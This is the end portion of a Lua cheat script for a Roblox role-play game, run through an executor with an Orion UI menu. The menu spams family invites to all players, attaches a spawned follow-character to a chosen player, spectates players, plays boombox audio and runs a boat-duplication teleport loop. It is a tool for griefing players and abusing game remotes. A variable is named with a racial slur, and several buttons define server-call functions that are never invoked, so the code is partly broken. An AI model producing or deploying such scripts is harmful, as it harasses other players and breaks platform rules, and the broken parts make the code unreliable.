    Name = "「 Auto Invite Players 」",
    Default = false,
    Callback = function(value186)
      v40 = value186

      if v40 then
        InviteAllPlayersLoop()
      end
    end,
  })
  Tab:AddButton({
    Name = "Invite All Players to Your Family",
    Callback = function()
      InvitePlayerToFamily = replicatedStorage:WaitForChild("Remotes")
        :WaitForChild("InvitePlayerToFamily")
      local localPlayer42 = players.LocalPlayer

      function InviteAllPlayers()
        for _, value187 in pairs(players:GetPlayers()) do
          if value187 ~= localPlayer42 then
            InvitePlayerToFamily:FireServer(value187.UserId, "FamilyInviteMenu")
          end
        end
      end

      InviteAllPlayers()
    end,
  })
  Tab:AddSection({ Name = "「 Child Controls 」" })

  localPlayer6 = players.LocalPlayer
  chasingPlayer = nil
  RegisterDropdown((Tab:AddDropdown({
    Name = "「 Select player to follow/Spectate 」",
    Default = "",
    Options = getgenv().SharedPlayersList,
    Callback = function(value188)
      if players:FindFirstChild(value188) then
        chasingPlayer = value188
        getgenv().SharedChasingPlayer = value188
      else
        chasingPlayer = nil
        getgenv().SharedChasingPlayer = nil
      end
    end,
  })))

  Tab:AddButton({
    Name = "Send Baby Girl",
    Callback = function()
      if not chasingPlayer then
        return
      end

      if not workspace:FindFirstChild(localPlayer6.Name)
        or not workspace[localPlayer6.Name]:FindFirstChild("FollowCharacter") then
        local function fireServer7()
          replicatedStorage.RE:FindFirstChild("1Bab1yFollo1w"):FireServer(unpack(args))
        end

        args = { "CharacterFollowSpawnPlayer", "BabyGirl" }
      end

      task.wait(0.2)

      if workspace:FindFirstChild(localPlayer6.Name) then
        for _, value189 in pairs(workspace[localPlayer6.Name]:GetChildren()) do
          if value189:IsA("BasePart") then
            value189.CanCollide = true
          end
        end
      end

      if workspace:FindFirstChild(chasingPlayer) and workspace:FindFirstChild(localPlayer6.Name)
        and workspace[localPlayer6.Name]:FindFirstChild("FollowCharacter") then
        workspace[localPlayer6.Name].FollowCharacter.Parent = workspace[chasingPlayer]

        if rawget(getgenv(), "RunService") then
          return
        end

        local genv = getgenv()
        genv.RunService = runService.Heartbeat:Connect(function()
          local followCharacter = workspace[chasingPlayer]:FindFirstChild("FollowCharacter")

          if followCharacter and followCharacter:FindFirstChild("Torso")
            and followCharacter.Torso:FindFirstChild("BodyPosition") then
            local humanoidRootPart22 = workspace[chasingPlayer]
              :FindFirstChild("HumanoidRootPart")

            if humanoidRootPart22 then
              followCharacter.Torso.BodyPosition.Position = humanoidRootPart22.Position
                - humanoidRootPart22.CFrame.LookVector * 3
              followCharacter.Torso.BodyGyro.CFrame = humanoidRootPart22.CFrame
            end
          end
        end)
      end
    end,
  })
  Tab:AddButton({
    Name = "Respawn Baby Girl",
    Callback = function()
      if rawget(getgenv(), "RunService") then
        getgenv().RunService:Disconnect()
        getgenv().RunService = nil
      end

      local function fireServer8()
        replicatedStorage.RE:FindFirstChild("1Bab1yFollo1w"):FireServer(unpack(args))
      end

      args = { "DeleteFollowCharacter" }
      args1 = { "CharacterFollowSpawnPlayer", "BabyGirl" }
      pcall(function()
        replicatedStorage.RE:FindFirstChild("1Bab1yFollo1w"):FireServer(unpack(args1))
      end)
    end,
  })
  Tab:AddButton({
    Name = "Send Baby Boy",
    Callback = function()
      if not chasingPlayer then
        return
      end

      if not workspace:FindFirstChild(localPlayer6.Name)
        or not workspace[localPlayer6.Name]:FindFirstChild("FollowCharacter") then
        local function fireServer9()
          replicatedStorage.RE:FindFirstChild("1Bab1yFollo1w"):FireServer(unpack(args))
        end

        args = { "CharacterFollowSpawnPlayer", "BabyBoy" }
      end

      task.wait(0.2)

      if workspace:FindFirstChild(localPlayer6.Name) then
        for _, value190 in pairs(workspace[localPlayer6.Name]:GetChildren()) do
          if value190:IsA("BasePart") then
            value190.CanCollide = true
          end
        end
      end

      if workspace:FindFirstChild(chasingPlayer) and workspace:FindFirstChild(localPlayer6.Name)
        and workspace[localPlayer6.Name]:FindFirstChild("FollowCharacter") then
        workspace[localPlayer6.Name].FollowCharacter.Parent = workspace[chasingPlayer]

        if rawget(getgenv(), "RunService") then
          return
        end

        local genv2 = getgenv()
        genv2.RunService = runService.Heartbeat:Connect(function()
          local followCharacter2 = workspace[chasingPlayer]:FindFirstChild("FollowCharacter")

          if followCharacter2 and followCharacter2:FindFirstChild("Torso")
            and followCharacter2.Torso:FindFirstChild("BodyPosition") then
            local humanoidRootPart23 = workspace[chasingPlayer]
              :FindFirstChild("HumanoidRootPart")

            if humanoidRootPart23 then
              followCharacter2.Torso.BodyPosition.Position = humanoidRootPart23.Position
                - humanoidRootPart23.CFrame.LookVector * 3
              followCharacter2.Torso.BodyGyro.CFrame = humanoidRootPart23.CFrame
            end
          end
        end)
      end
    end,
  })
  Tab:AddButton({
    Name = "Respawn Baby Boy",
    Callback = function()
      if rawget(getgenv(), "RunService") then
        getgenv().RunService:Disconnect()
        getgenv().RunService = nil
      end

      local function fireServer10()
        replicatedStorage.RE:FindFirstChild("1Bab1yFollo1w"):FireServer(unpack(args))
      end

      args = { "DeleteFollowCharacter" }

      local function fireServer11()
        replicatedStorage.RE:FindFirstChild("1Bab1yFollo1w"):FireServer(unpack(args1))
      end

      args1 = { "CharacterFollowSpawnPlayer", "BabyBoy" }
    end,
  })

  players3 = players

  function f15(p48)
    if p48 and typeof(p48) == "RBXScriptConnection" then
      p48:Disconnect()
    end
  end

  Tab:AddToggle({
    Name = "「 Spectate Player 」",
    Default = false,
    Callback = function(value191)
      local currentCamera4 = workspace.CurrentCamera

      if not currentCamera4 then
        return
      end

      if value191 then
        if not chasingPlayer then
          return
        elseif not getgenv().CameraConnection then
          local connect11 = runService.Heartbeat:Connect(function()
            local findFirstChild45 = players3:FindFirstChild(chasingPlayer)

            if findFirstChild45 and findFirstChild45.Character then
              local humanoid22 = findFirstChild45.Character:FindFirstChildOfClass("Humanoid")

              if humanoid22 then
                currentCamera4.CameraSubject = humanoid22
                return
              end
            end

            f15(getgenv().CameraConnection)
            getgenv().CameraConnection = nil

            if localPlayer6 and localPlayer6.Character then
              local humanoid23 = localPlayer6.Character:FindFirstChildOfClass("Humanoid")

              if humanoid23 then
                currentCamera4.CameraSubject = humanoid23
              end
            end
          end)

          if connect11 then
            getgenv().CameraConnection = connect11
          end
        end
      else
        f15(getgenv().CameraConnection)
        getgenv().CameraConnection = nil

        if localPlayer6 and localPlayer6.Character then
          local humanoid24 = localPlayer6.Character:FindFirstChildOfClass("Humanoid")

          if humanoid24 then
            currentCamera4.CameraSubject = humanoid24
          end
        end
      end
    end,
  })
  Tab:AddSection({ Name = "「 Boombox 」(GAMEPASS!)" })

  musicId = ""

  Tab:AddTextbox({
    Name = "「 Enter Music ID 」",
    Default = "",
    TextDisappear = false,
    Callback = function(value192) musicId = value192 end,
  })
  Tab:AddButton({
    Name = "Play Boombox Music",
    Callback = function()
      if musicId ~= "" then
        args = { "ToolMusicText", musicId }
        replicatedStorage:WaitForChild("RE"):WaitForChild("PlayerToolEvent"):FireServer(
          unpack(args)
        )
      end
    end,
  })
  Tab:AddDropdown({
    Name = "Music For Boombox",
    Options = {
      "PLAYBOI CARTTI - JUMPIN", "Phonk", "Dreaming", "Poland", "Life Styl3", "Porsche?",
      "Pushing Forward", "Universe", "Funk Festa", "Goofy Phonk",
    },
    Callback = function(value193)
      Nigga = ({
        ["PLAYBOI CARTTI - JUMPIN"] = "136089291723510",
        Phonk = "17422173467",
        Dreaming = "92770692696583",
        Poland = "89446012745308",
        ["Life Styl3"] = "106431836746309",
        ["Porsche?"] = "6789012345",
        ["Pushing Forward"] = "134037306729704",
        Universe = "118888943008373",
        ["Funk Festa"] = "103409297553965",
        ["Goofy Phonk"] = "105832154444494",
      })[value193]

      if Nigga then
        args = { "ToolMusicText", Nigga }
        replicatedStorage:WaitForChild("RE"):WaitForChild("PlayerToolEvent"):FireServer(
          unpack(args)
        )
      end
    end,
  })
  Tab:AddSection({ Name = "「 Spam Function 」" })
  Tab:AddToggle({
    Name = "Duplicate Boat",
    Default = false,
    Callback = function(value194)
      toggleState = value194

      if value194 then
        players3 = players
        Player = players3.LocalPlayer
        v38 = Player.Character or Player.CharacterAdded:Wait()
        RootPart = v38:WaitForChild("HumanoidRootPart")
        Humanoid = v38:FindFirstChildOfClass("Humanoid")

        function canoeSpam()
          molestado1 = workspace.WorkspaceCom:FindFirstChild("001_CanoeCloneButton")

          if not molestado1 then
            return
          end

          button = molestado1:FindFirstChild("Button")

          if not button then
            return
          end

          clickDetector = button:FindFirstChild("ClickDetector")

          if not clickDetector then
            return
          end

          while toggleState do
            task.wait()
            RootPart.CFrame = button.CFrame
            task.wait(0.1)
            fireclickdetector(clickDetector)
            task.wait(0.5)
            molestado2 = workspace.WorkspaceCom:FindFirstChild("001_CanoeStorage")

            if molestado2 then
              canoe = molestado2:FindFirstChild("Canoe")

              if canoe and canoe:FindFirstChild("VehicleSeat") then
                repeat
                  RootPart.CFrame = canoe.VehicleSeat.CFrame
                    + Vector3.new(0, math.random(-1, 1), 0)
                  task.wait()
                until Humanoid.Sit

                task.wait(0.2)
                RootPart.CFrame = CFrame.new(math.random(-40, 40), 4.549, math.random(-40, 40))
                task.wait(0.2)
                Humanoid.Sit = false
                canoe.Name = "Boattest"
              end
            end
          end
        end

        task.spawn(canoeSpam)
      end
    end,
  })
end

OrionLib:Init()
task.wait(0)

if type(updatePlayersList) ~= "function" then
  function updatePlayersList() end
end

task.spawn(function()
  while true do
    pcall(updatePlayersList)
    task.wait(10)
  end
end)